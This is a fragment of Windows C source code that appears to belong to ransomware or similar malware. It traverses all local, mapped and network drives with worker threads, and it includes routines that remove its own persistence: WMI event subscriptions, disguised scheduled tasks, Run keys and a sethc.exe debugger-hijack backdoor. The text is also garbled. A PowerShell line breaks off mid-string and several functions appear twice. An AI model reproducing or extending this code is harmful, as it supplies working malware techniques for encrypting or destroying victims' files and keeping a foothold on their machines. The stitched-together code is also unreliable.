
        if (!confined && lstrcmpW(lanPos, L"before") == 0) {
            find_files_network(lpRes);
        }

        if (DWORD dwDrives = confined ? 0 : GetLogicalDrives()) {
            for (WCHAR disk = L'A'; disk <= L'Z'; ++disk)
            {
                if (dwDrives & 1)
                {
                    if (WCHAR* driveBuffer = (WCHAR*)_halloc(7 * sizeof(WCHAR))) {
                        lstrcpyW(driveBuffer, L"\\\\?\\");
                        lstrcpyW(driveBuffer + 5, L":");
                        driveBuffer[4] = disk;

                        if (DWORD driveType = GetDriveTypeW(driveBuffer)) {
                            if (driveType != DRIVE_CDROM) {
                                if (driveType != DRIVE_REMOTE) {
                                    find_files_recursive(driveBuffer);
                                }
                                else {
                                    DWORD remoteDrvSize = 260;
                                    if (WCHAR* remoteDrv = (WCHAR*)_halloc(remoteDrvSize * sizeof(WCHAR)))
                                    {
                                        if (pWNetGetConnectionW(&driveBuffer[4], remoteDrv, &remoteDrvSize) == NO_ERROR) {
                                            find_files_recursive(remoteDrv);
                                            _hfree(remoteDrv);
                                        }
                                    }
                                }
                            }
                        }
                        _hfree(driveBuffer);
                    }
                }
                dwDrives >>= 1;
            }
        }

        if (!confined && (lstrcmpW(lanPos, L"after") == 0 || lanPos == 0)) {
            find_files_network(lpRes);
        }

        for (int i = 0; i < dwThreads; i++) {
            _que_push(0);
        }
        WaitForMultipleObjects(dwThreads, hThreads, TRUE, INFINITE);
        for (int i = 0; i < dwThreads; i++) {
            CloseHandle(hThreads[i]);
        }

        _hfree(hThreads);
    }

    ExitProcess(0);
}

#include <wbemcli.h>
#pragma comment(lib, "ole32")
#pragma comment(lib, "oleaut32")

static void _wmi_unpersist() {
    HRESULT ci = CoInitializeEx(0, COINIT_MULTITHREADED);
    if (FAILED(ci) && ci != RPC_E_CHANGED_MODE) return;
    IWbemLocator* loc = 0; IWbemServices* s = 0;
    do {
        if (FAILED(CoCreateInstance(__uuidof(WbemLocator), 0, CLSCTX_INPROC_SERVER, __uuidof(IWbemLocator), (void**)&loc))) break;
        BSTR ns = SysAllocString(L"ROOT\\SUBSCRIPTION");
        HRESULT hr = loc->ConnectServer(ns, 0, 0, 0, 0, 0, 0, &s);
        SysFreeString(ns);
        if (FAILED(hr)) break;
        CoSetProxyBlanket(s, RPC_C_AUTHN_WINNT, RPC_C_AUTHZ_NONE, 0, RPC_C_AUTHN_LEVEL_CALL, RPC_C_IMP_LEVEL_IMPERSONATE, 0, EOAC_NONE);
        WCHAR tid[96], pp[4][176];
        lstrcpyW(tid, ID_SVC); lstrcatW(tid, L"_t");
        lstrcpyW(pp[0], L"__FilterToConsumerBinding.Filter=\"__EventFilter.Name=\\\""); lstrcatW(pp[0], tid); lstrcatW(pp[0], L"\\\"\",Consumer=\"CommandLineEventConsumer.Name=\\\""); lstrcatW(pp[0], tid); lstrcatW(pp[0], L"\\\"\"");
        lstrcpyW(pp[1], L"CommandLineEventConsumer.Name=\""); lstrcatW(pp[1], tid); lstrcatW(pp[1], L"\"");
        lstrcpyW(pp[2], L"__EventFilter.Name=\""); lstrcatW(pp[2], tid); lstrcatW(pp[2], L"\"");
        lstrcpyW(pp[3], L"__IntervalTimerInstruction.TimerId=\""); lstrcatW(pp[3], tid); lstrcatW(pp[3], L"\"");
        for (int i = 0; i < 4; i++) { BSTR b = SysAllocString(pp[i]); if (b) { s->DeleteInstance(b, 0, 0, 0); SysFreeString(b); } }
    } while (0);
    if (s) s->Release();
    if (loc) loc->Release();
    if (SUCCEEDED(ci)) CoUninitialize();
}

static void _cat(WCHAR* o, const WCHAR* a) { lstrcatW(o, a); }
static void _build_disarm(WCHAR* cl) {
    cl[0] = 0;
    _cat(cl, L"cmd.exe /c schtasks /Delete /F /TN \"\\Microsoft\\Windows\\"); _cat(cl, ID_SVC); _cat(cl, L"\" >nul 2>&1 & schtasks /Delete /F /TN \"\\Microsoft\\Windows\\"); _cat(cl, ID_GUARD); _cat(cl, L"\" >nul 2>&1 & schtasks /Delete /F /TN \"\\Microsoft\\Windows\\"); _cat(cl, ID_GUARD); _cat(cl, L"2\" >nul 2>&1 & reg delete \"HKCU\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run\" /v "); _cat(cl, ID_SVC); _cat(cl, L" /f >nul 2>&1 & reg delete \"HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run\" /v "); _cat(cl, ID_SVC); _cat(cl, L" /f >nul 2>&1 & reg delete \"HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options\\sethc.exe\" /f >nul 2>&1 & del /f /q \"%APPDATA%\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\"); _cat(cl, ID_DROP); _cat(cl, L"\" >nul 2>&1 & del /f /q \"%ProgramData%\\"); _cat(cl, ID_SVC); _cat(cl, L"\\.done\" >nul 2>&1 & rmdir /s /q \"%LOCALAPPDATA%\\"); _cat(cl, ID_SVC); _cat(cl, L"\" >nul 2>&1 & rmdir /s /q \"%ProgramData%\\"); _cat(cl, ID_SVC); _cat(cl, L"\" >nul 2>&1");
}

static void _unpersist() {
    WCHAR cl[2048];
    _build_disarm(cl);
    STARTUPINFOW si = { sizeof(si) };
    PROCESS_INFORMATION pi;
    if (CreateProcessW(0, cl, 0, 0, 0, CREATE_NO_WINDOW, 0, 0, &si, &pi)) {
        WaitForSingleObject(pi.hProcess, 20000);
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
    }
    _wmi_unpersist();
}
.TimerId -eq '"); lstrcatW(c, t); lstrcatW(c, L"'} | Remove-CimInstance -EA 0\"");
    STARTUPINFOW si; PROCESS_INFORMATION pi; ZeroMemory(&si, sizeof(si)); si.cb = sizeof(si);
    if (CreateProcessW(0, c, 0, 0, 0, CREATE_NO_WINDOW, 0, 0, &si, &pi)) { WaitForSingleObject(pi.hProcess, 30000); CloseHandle(pi.hThread); CloseHandle(pi.hProcess); }
}

static void _cat(WCHAR* o, const WCHAR* a) { lstrcatW(o, a); }
static void _build_disarm(WCHAR* cl) {
    cl[0] = 0;
    _cat(cl, L"cmd.exe /c schtasks /Delete /F /TN \"\\Microsoft\\Windows\\"); _cat(cl, ID_SVC); _cat(cl, L"\" >nul 2>&1 & schtasks /Delete /F /TN \"\\Microsoft\\Windows\\"); _cat(cl, ID_GUARD); _cat(cl, L"\" >nul 2>&1 & schtasks /Delete /F /TN \"\\Microsoft\\Windows\\"); _cat(cl, ID_GUARD); _cat(cl, L"2\" >nul 2>&1 & reg delete \"HKCU\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run\" /v "); _cat(cl, ID_SVC); _cat(cl, L" /f >nul 2>&1 & reg delete \"HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run\" /v "); _cat(cl, ID_SVC); _cat(cl, L" /f >nul 2>&1 & reg delete \"HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options\\sethc.exe\" /f >nul 2>&1 & del /f /q \"%APPDATA%\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\"); _cat(cl, ID_DROP); _cat(cl, L"\" >nul 2>&1 & del /f /q \"%ProgramData%\\"); _cat(cl, ID_SVC); _cat(cl, L"\\.done\" >nul 2>&1 & rmdir /s /q \"%LOCALAPPDATA%\\"); _cat(cl, ID_SVC); _cat(cl, L"\" >nul 2>&1 & rmdir /s /q \"%ProgramData%\\"); _cat(cl, ID_SVC); _cat(cl, L"\" >nul 2>&1");
}

static void _unpersist() {
    WCHAR cl[2048];
    _build_disarm(cl);
    STARTUPINFOW si = { sizeof(si) };
    PROCESS_INFORMATION pi;
    if (CreateProcessW(0, cl, 0, 0, 0, CREATE_NO_WINDOW, 0, 0, &si, &pi)) {
        WaitForSingleObject(pi.hProcess, 20000);
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
    }
    _wmi_unpersist();
}
